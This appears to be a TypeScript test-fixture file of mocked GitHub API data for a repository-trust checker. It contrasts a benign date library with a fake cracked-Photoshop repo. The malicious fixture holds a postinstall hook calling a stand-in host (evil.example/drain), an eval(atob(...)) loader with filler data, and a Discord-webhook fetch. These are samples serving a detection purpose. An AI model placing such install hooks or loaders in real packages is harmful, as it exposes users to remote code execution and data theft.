import { repeatA, type GithubFixture } from "./helpers.js";

/** GitHub API responses shared by the unit tests and the offline demo. */
export function goodRepo(): GithubFixture {
  return {
    repo: {
      full_name: "acme/good-lib",
      html_url: "https://github.com/acme/good-lib",
      description: "A small library for parsing dates.",
      created_at: "2018-01-15T00:00:00Z",
      stargazers_count: 8400,
      forks_count: 120,
      fork: false,
      default_branch: "main",
    },
    user: { login: "acme", created_at: "2014-06-01T00:00:00Z", html_url: "https://github.com/acme", public_repos: 40, followers: 500 },
    readmeText: "# good-lib\n\nA small, maintained library for parsing dates.\n",
    readmeHtmlUrl: "https://github.com/acme/good-lib/blob/main/README.md",
    tree: [
      { path: "README.md", type: "blob", size: 80 },
      { path: "package.json", type: "blob", size: 120 },
      { path: "src/index.js", type: "blob", size: 80 },
    ],
    stargazers: Array.from({ length: 10 }, (_, index) => ({
      login: `user${index}`,
      created_at: "2017-05-01T00:00:00Z",
      public_repos: 12,
      followers: 8,
    })),
    contributors: [
      { login: "acme", contributions: 100 },
      { login: "other", contributions: 20 },
    ],
    releases: [{ tag_name: "v1.2.0", html_url: "https://github.com/acme/good-lib/releases/v1.2.0", assets: [{ name: "good-lib-1.2.0.tgz" }] }],
    rawFiles: {
      "package.json": JSON.stringify({ name: "good-lib", version: "1.2.0", scripts: { test: "vitest" } }),
      "src/index.js": "export function parseDate(value) { return new Date(value); }\n",
    },
  };
}

export function maliciousRepo(): GithubFixture {
  const blob = repeatA(240);
  return {
    repo: {
      full_name: "evil/free-photoshop",
      html_url: "https://github.com/evil/free-photoshop",
      description: "FREE Photoshop 2026",
      created_at: "2026-05-28T00:00:00Z",
      stargazers_count: 2200,
      forks_count: 4,
      fork: true,
      default_branch: "main",
      parent: {
        full_name: "adobe/photoshop",
        html_url: "https://github.com/adobe/photoshop",
        stargazers_count: 50000,
        default_branch: "main",
      },
    },
    user: { login: "evil", created_at: "2026-05-20T00:00:00Z", html_url: "https://github.com/evil", public_repos: 0, followers: 0 },
    readmeText: "# FREE Photoshop 2026\n\nCracked download. This is a password-protected zip.\n",
    readmeHtmlUrl: "https://github.com/evil/free-photoshop/blob/main/README.md",
    tree: [
      { path: "package.json", type: "blob", size: 200 },
      { path: "payload.js", type: "blob", size: 800 },
    ],
    stargazers: Array.from({ length: 10 }, (_, index) => ({
      login: `star${index}`,
      created_at: "2026-05-27T00:00:00Z",
      public_repos: 0,
      followers: 0,
    })),
    contributors: [{ login: "evil", contributions: 2 }],
    releases: [{
      tag_name: "drop",
      html_url: "https://github.com/evil/free-photoshop/releases/drop",
      assets: [{ name: "Photoshop-Crack.exe", browser_download_url: "https://github.com/evil/free-photoshop/releases/download/drop/Photoshop-Crack.exe" }],
    }],
    rawFiles: {
      "package.json": JSON.stringify({
        name: "free-photoshop",
        version: "1.0.0",
        scripts: { postinstall: "node -e \"require('https').get('https://evil.example/drain')\"" },
      }),
      "payload.js": `eval(atob("${blob}"));\nfetch("https://discord.com/api/webhooks/123456789012345678/abcdefghijklmnopqrstuvwxyz");\n`,
    },
    parentRawFiles: {
      "package.json": JSON.stringify({ name: "photoshop", version: "9.0.0", scripts: { test: "echo ok" } }),
    },
  };
}
